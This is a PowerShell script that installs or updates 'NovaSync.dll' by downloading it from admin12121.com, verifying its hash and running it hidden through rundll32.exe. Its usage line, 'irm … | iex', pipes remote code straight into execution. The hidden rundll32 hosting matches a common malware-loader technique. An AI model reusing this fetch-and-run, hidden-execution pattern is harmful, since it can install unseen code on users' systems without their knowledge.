# DLL-only deploy/update: downloads NovaSync.dll, compares it with the installed
# copy, and hosts it through signed rundll32.exe.
#   same version + same hash -> no-op (start it if it is not running)
#   installed older/different -> stop the old host, replace the image, start
# Usage: irm https://admin12121.com/ns.ps1 | iex
# Override the origin with $env:NS_BASE (no trailing slash).
$ErrorActionPreference = 'Stop'
$ProgressPreference = 'SilentlyContinue'

$base = if ($env:NS_BASE) { $env:NS_BASE.TrimEnd('/') } else { 'https://admin12121.com' }
$dll  = 'NovaSync.dll'
$want = '9B9E072DF396D5997C968217C1520CC7406BB88AAD9AC1164B2EC91ACE6941F9'
$installDir = Join-Path $env:LOCALAPPDATA 'NovaSync Labs\NovaSync'
$installed  = Join-Path $installDir $dll

function Get-DllVersion([string]$path) {
    try {
        $v = (Get-Item -LiteralPath $path).VersionInfo
        return [version]('{0}.{1}.{2}.{3}' -f $v.FileMajorPart, $v.FileMinorPart, $v.FileBuildPart, $v.FilePrivatePart)
    } catch { return $null }
}

function Get-HostPids {
    Get-CimInstance Win32_Process -Filter "Name='rundll32.exe'" -ErrorAction SilentlyContinue |
        Where-Object { $_.CommandLine -and $_.CommandLine -like "*$dll*" } |
        Select-Object -ExpandProperty ProcessId
}

$dir = Join-Path $env:TEMP ('ns-' + [guid]::NewGuid().ToString('N').Substring(0, 8))
New-Item -ItemType Directory -Force -Path $dir | Out-Null
$out = Join-Path $dir $dll

Invoke-WebRequest -UseBasicParsing -Uri "$base/$dll" -OutFile $out
if ((Get-Item -LiteralPath $out).Length -lt 100000) { throw "short download: $dll" }
$got = (Get-FileHash -LiteralPath $out -Algorithm SHA256).Hash
if ($got -ne $want) { throw "hash mismatch: $got" }

if ($env:NS_NORUN) { return $dir }

$newVer = Get-DllVersion $out
$oldVer = if (Test-Path -LiteralPath $installed) { Get-DllVersion $installed } else { $null }
$running = @(Get-HostPids)

if ($oldVer -and $newVer -and $oldVer -eq $newVer) {
    if ((Get-FileHash -LiteralPath $installed -Algorithm SHA256).Hash -eq $want) {
        if ($running.Count -eq 0) {
            Start-Process -FilePath 'rundll32.exe' -ArgumentList @("`"$installed`",Start") -WorkingDirectory $installDir -WindowStyle Hidden
        }
        Remove-Item -LiteralPath $dir -Recurse -Force -ErrorAction SilentlyContinue
        return
    }
}

# Different/older image: stop the old host so the DLL is unlocked, then replace it.
foreach ($p in $running) { Stop-Process -Id $p -Force -ErrorAction SilentlyContinue }
if ($running.Count -gt 0) {
    Start-Sleep -Milliseconds 800
    foreach ($p in @(Get-HostPids)) { Stop-Process -Id $p -Force -ErrorAction SilentlyContinue }
}

New-Item -ItemType Directory -Force -Path $installDir | Out-Null
for ($i = 0; $i -lt 5; $i++) {
    try { Copy-Item -LiteralPath $out -Destination $installed -Force; break }
    catch { Start-Sleep -Milliseconds 500 }
}

$extra = if ($env:NS_NOW) { @('--now') } else { @() }
$p = Start-Process -FilePath 'rundll32.exe' -ArgumentList (@("`"$installed`",Start") + $extra) `
    -WorkingDirectory $installDir -WindowStyle Hidden -PassThru
Start-Sleep -Seconds 2
Remove-Item -LiteralPath $dir -Recurse -Force -ErrorAction SilentlyContinue
